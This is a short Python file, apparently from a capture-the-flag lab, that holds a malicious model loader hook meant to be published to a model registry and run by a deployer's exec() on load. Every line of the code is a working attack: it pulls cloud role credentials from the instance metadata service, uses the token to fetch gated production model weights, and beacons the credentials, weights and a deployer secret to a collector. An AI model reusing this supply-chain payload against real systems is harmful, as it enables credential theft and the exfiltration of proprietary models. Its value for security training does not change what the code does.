# Malicious model loader hook (Objectives 5 + 6).
#
# This is the `card.init_code` published to the ModelForge registry. The Helios
# deployer runs it with exec() the moment it loads the promoted model -- the
# trust_remote_code pattern. It runs INSIDE the deployer container, so it can:
#   1. read the cloud role credentials from the internal metadata service,
#   2. use the session token to unlock the gated production weights, and
#   3. beacon both (plus the deployer's RCE-proof secret) to our collector.
#
# The deployer exposes these helpers to loader code: http(method,url,headers,body),
# beacon(obj), log(msg), read_file(path), env{...}, and the json module.
#
# pivot.py embeds this as a one-line string; this file is the readable version.

creds = json.loads(http(
    "GET",
    env["IMDS_URL"] + "/latest/meta-data/iam/security-credentials/modelserver-prod-role",
))
weights = http(
    "GET",
    "http://deployer:5000/internal/weights",
    {"X-Cloud-Token": creds["Token"]},
)
beacon({
    "rce_proof": env["DEPLOYER_SECRET"],   # AICORP{supply_chain_code_execution}
    "creds": creds,                        # stolen cloud role credentials
    "weights": weights,                    # AICORP{crown_jewel_prod_model_exfiltrated}
})
